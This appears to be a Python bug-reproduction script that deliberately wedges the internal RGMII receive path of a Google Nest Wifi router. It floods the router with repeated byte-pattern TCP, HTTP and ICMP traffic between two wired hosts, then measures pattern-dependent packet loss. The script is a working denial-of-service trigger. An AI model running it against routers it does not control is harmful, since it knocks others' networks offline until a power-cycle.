#!/usr/bin/env python3
"""On-demand reproducer for Google Nest Wifi (H2D / MISTRAL) RGMII RX byte-pattern wedge.

Requires two wired hosts on opposite RJ45 ports of the Nest Wifi (Bridge Mode):
  1. On Host B (downstream RJ45 port, e.g. 192.168.0.25):
       python3 repro.py partner --bind 192.168.0.25
  2. On Host A (upstream RJ45 port, e.g. 192.168.0.12):
       python3 repro.py trigger --router 192.168.0.18 --partner 192.168.0.25

WARNING: This intentionally wedges the Nest Wifi router's internal QCA8334 -> QCS404
RGMII RX path into the persistent byte-corruption state (requires a 30s cold power-cycle
to recover). Only run on your own test hardware.
"""

from __future__ import annotations

import argparse
import json
import re
import socket
import subprocess
import sys
import threading
import time

PAYLOAD_TCP = b"\x25\x2d\x35\xa5" * 16384


def run_partner(bind_ip: str, port: int, timeout_s: int) -> int:
    stop_at = time.time() + timeout_s
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((bind_ip, port))
    srv.listen(16)
    srv.settimeout(1.0)
    print(f"Partner listening on {bind_ip}:{port} for up to {timeout_s}s...", flush=True)

    def handle(conn: socket.socket) -> None:
        conn.settimeout(2.0)

        def sender() -> None:
            try:
                while time.time() < stop_at:
                    conn.sendall(PAYLOAD_TCP)
            except OSError:
                pass

        threading.Thread(target=sender, daemon=True).start()
        try:
            while time.time() < stop_at:
                if not conn.recv(65536):
                    break
        except OSError:
            pass
        finally:
            conn.close()

    try:
        while time.time() < stop_at:
            try:
                conn, _ = srv.accept()
                threading.Thread(target=handle, args=(conn,), daemon=True).start()
            except socket.timeout:
                pass
    finally:
        srv.close()
    print("Partner exited.", flush=True)
    return 0


def ping_pat(host: str, pat: str, cnt: int = 10, sz: int = 14, interval: str = "0.05") -> tuple[int, int]:
    cmd = ["ping", "-c", str(cnt), "-i", interval, "-W", "1", "-s", str(sz), "-p", pat, host]
    r = subprocess.run(cmd, capture_output=True, text=True)
    m = re.search(r"(\d+) packets transmitted, (\d+) received", r.stdout)
    return (int(m.group(2)), int(m.group(1))) if m else (0, cnt)


def get_uptime(host: str) -> int:
    for _ in range(3):
        s = socket.socket()
        s.settimeout(1.5)
        try:
            s.connect((host, 80))
            s.sendall(
                f"GET /api/v1/status HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode("ascii")
            )
            raw = b"".join(iter(lambda: s.recv(4096), b""))
            if b"200 OK" in raw:
                return int(json.loads(raw.split(b"\r\n\r\n", 1)[1])["system"]["uptime"])
        except Exception:
            pass
        finally:
            s.close()
    return -1


def run_trigger(router: str, partner: str, port: int, duration: int) -> int:
    up_before = get_uptime(router)
    b00 = ping_pat(router, "00", 10, 14)
    b2d = ping_pat(router, "2d", 10, 14)
    print(f"[BEFORE] uptime={up_before}s | sz=14 00={b00[0]}/{b00[1]} 2d={b2d[0]}/{b2d[1]}", flush=True)

    stop_ev = threading.Event()
    stats = {"tcp_tx": 0, "tcp_rx": 0, "hok": 0, "herr": 0, "irx": 0, "itx": 0}
    lock = threading.Lock()

    def tcp_worker() -> None:
        s = socket.socket()
        s.settimeout(2.0)
        try:
            s.connect((partner, port))

            def rx_loop() -> None:
                tot = 0
                try:
                    while not stop_ev.is_set():
                        d = s.recv(65536)
                        if not d:
                            break
                        tot += len(d)
                except OSError:
                    pass
                with lock:
                    stats["tcp_rx"] += tot

            rt = threading.Thread(target=rx_loop, daemon=True)
            rt.start()
            tx = 0
            while not stop_ev.is_set():
                try:
                    s.sendall(PAYLOAD_TCP)
                    tx += len(PAYLOAD_TCP)
                except OSError:
                    break
            with lock:
                stats["tcp_tx"] += tx
            s.close()
            rt.join(timeout=1.0)
        except OSError:
            pass

    def http_worker() -> None:
        req = (
            f"GET /api/v1/status HTTP/1.1\r\nHost: {router}\r\n"
            f"User-Agent: rgmii-repro\r\nConnection: close\r\n\r\n"
        ).encode("ascii")
        ok = err = 0
        while not stop_ev.is_set():
            s = socket.socket()
            s.settimeout(1.5)
            try:
                s.connect((router, 80))
                s.sendall(req)
                if b"200 OK" in s.recv(4096):
                    ok += 1
                else:
                    err += 1
            except OSError:
                err += 1
            finally:
                s.close()
        with lock:
            stats["hok"] += ok
            stats["herr"] += err

    def icmp_worker() -> None:
        while not stop_ev.is_set():
            rx, tx = ping_pat(router, "252d35a5", 100, 1472, "0.005")
            with lock:
                stats["irx"] += rx
                stats["itx"] += tx

    threads = (
        [threading.Thread(target=tcp_worker) for _ in range(2)]
        + [threading.Thread(target=http_worker) for _ in range(2)]
        + [threading.Thread(target=icmp_worker) for _ in range(2)]
    )
    t0 = time.monotonic()
    for t in threads:
        t.start()
    time.sleep(duration)
    stop_ev.set()
    for t in threads:
        t.join(timeout=3.0)
    el = time.monotonic() - t0
    print(
        f"[TRIGGER {el:.1f}s] switch_tcp={stats['tcp_tx']*8/el/1e6:.0f}tx/"
        f"{stats['tcp_rx']*8/el/1e6:.0f}rx Mbps | http={stats['hok']}ok/{stats['herr']}err | "
        f"duplex_icmp={stats['irx']}/{stats['itx']}",
        flush=True,
    )

    time.sleep(3.0)
    up_after = get_uptime(router)
    print(f"[AFTER] uptime={up_after}s (was {up_before}s, reboot={up_after != -1 and up_before != -1 and up_after < up_before})", flush=True)
    for pat in ["00", "25", "52", "2d", "d2", "a5", "5a", "ad", "da"]:
        rx, tx = ping_pat(router, pat, 10, 14, "0.05")
        print(f"  sz=14 pat={pat}: {rx:>2}/{tx}", flush=True)
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description="On-demand Nest Wifi H2D RGMII RX wedge reproducer.")
    sub = parser.add_subparsers(dest="mode", required=True)

    p_part = sub.add_parser("partner", help="Run bidirectional TCP partner on the downstream RJ45 host")
    p_part.add_argument("--bind", required=True, help="Local IP on the downstream Nest Wifi port")
    p_part.add_argument("--port", type=int, default=52099)
    p_part.add_argument("--timeout", type=int, default=120)

    p_trig = sub.add_parser("trigger", help="Run trigger load from the upstream RJ45 host")
    p_trig.add_argument("--router", required=True, help="Nest Wifi router IP (e.g. 192.168.0.18)")
    p_trig.add_argument("--partner", required=True, help="Downstream partner IP (e.g. 192.168.0.25)")
    p_trig.add_argument("--port", type=int, default=52099)
    p_trig.add_argument("--duration", type=int, default=13, help="Trigger burst duration in seconds (default: 13)")

    args = parser.parse_args()
    if args.mode == "partner":
        return run_partner(args.bind, args.port, args.timeout)
    return run_trigger(args.router, args.partner, args.port, args.duration)


if __name__ == "__main__":
    sys.exit(main())
